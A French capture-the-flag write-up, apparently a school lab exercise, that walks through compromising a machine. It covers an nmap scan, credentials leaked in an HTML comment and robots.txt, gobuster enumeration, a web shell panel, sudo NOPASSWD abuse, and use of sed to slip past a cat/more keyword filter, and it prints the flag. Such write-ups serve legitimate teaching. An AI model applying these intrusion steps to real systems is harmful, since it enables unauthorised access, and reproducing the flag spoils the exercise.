# H4ck3rz

## Techniques used
Tout d'abord j'ai effectué un scan nmap pour voir quels ports étaient ouverts sur la machine :
```bash
nmap -sV -p- 10.10.0.13
```
J'ai vu qu'il y avait deux ports ouverts : le port 22 pour du SSH et le port 80 pour un serveur web Apache.

Je suis donc allé voir ce qui tournait sur le site web. En inspectant le code source de la page d'accueil avec `Ctrl+U`, j'ai trouvé un commentaire laissé par le créateur qui donnait son pseudo :
```html
<!-- Remember username: d4rk_T1t0u4N -->
```

Ensuite j'ai regardé le fichier `robots.txt` et j'ai vu qu'il cachait un dossier nommé `/1337_53CR37_l41r`. En allant dessus, il y avait un message qui donnait directement un mot de passe :
```text
password to my super future 42sh: 8ES7_SHeLL_Ev4H
```

À ce moment-là j'ai tout de suite essayé de me connecter en SSH avec ce nom d'utilisateur et ce mot de passe, mais ça n'a pas marché (Permission denied).

J'ai donc utilisé `gobuster` pour trouver d'autres pages sur le site web, et j'ai trouvé `login.php` et `portal.php`. 
Je suis allé sur la page de connexion, j'ai entré les identifiants trouvés et cette fois ça a marché ! J'ai été redirigé sur un portail qui proposait un "Shell Panel" pour taper des commandes directement sur le serveur avec l'utilisateur `www-data`.

J'ai tapé `sudo -l` pour voir mes droits, et j'ai vu que je pouvais exécuter n'importe quelle commande en tant que l'utilisateur `titouan` sans avoir besoin de mot de passe. 

En allant voir dans son dossier `/home/titouan`, j'ai bien vu le fichier `user.txt`. J'ai essayé de le lire avec `cat` ou `more`, mais le site me renvoyait un message d'erreur disant que ces mots-clés étaient interdits. J'ai donc utilisé `sed` à la place pour contourner le filtre, et le flag s'est affiché :
```text
EPI{71me_70_D0_7H05E_NcuR5e2}
```

----- 

## Tools used
J'ai utilisé nmap pour le scan des ports, gobuster pour trouver les pages cachées du site, le navigateur pour inspecter le code source et me connecter au portail, sudo pour passer sur l'utilisateur titouan, et sed pour lire le fichier sans déclencher le filtre.

-----

## Commands typed and their output

### Commande 1 : Scan nmap
```bash
nmap -sV -p- 10.10.0.13
```
Cette commande permet de scanner tous les ports ouverts sur la machine.
```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4
80/tcp open  http    Apache httpd 2.4.68 ((Debian))
```

### Commande 2 : Recherche de fichiers avec gobuster
```bash
gobuster dir -u http://10.10.0.13/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php
```
Cette commande permet de chercher les pages php qui existent sur le serveur.
```text
login.php            (Status: 200)
portal.php           (Status: 302)
```

### Commande 3 : Vérification des droits sudo
```bash
sudo -l
```
Cette commande permet de voir ce que l'utilisateur a le droit de faire avec sudo.
```text
User www-data may run the following commands on h4xx0r_pc:
    (titouan) NOPASSWD: ALL
```

### Commande 4 : Liste des fichiers de titouan
```bash
sudo -u titouan ls -la /home/titouan
```
Cette commande permet de lister les fichiers dans le home de titouan en utilisant ses droits.
```text
drwx------ 1 titouan titouan 4096 Aug 27 09:35 .
-rwsrwsrwt 1 root    root 1298416 Aug 27 09:35 42sh
-r-------- 1 titouan titouan   30 Jul 23 13:42 user.txt
```

### Commande 5 : Lecture du flag avec sed
```bash
sudo -u titouan sed '' /home/titouan/user.txt
```
Cette commande permet d'afficher le contenu du fichier user.txt pour avoir le flag sans utiliser cat qui était bloqué.
```text
EPI{71me_70_D0_7H05E_NcuR5e2}
```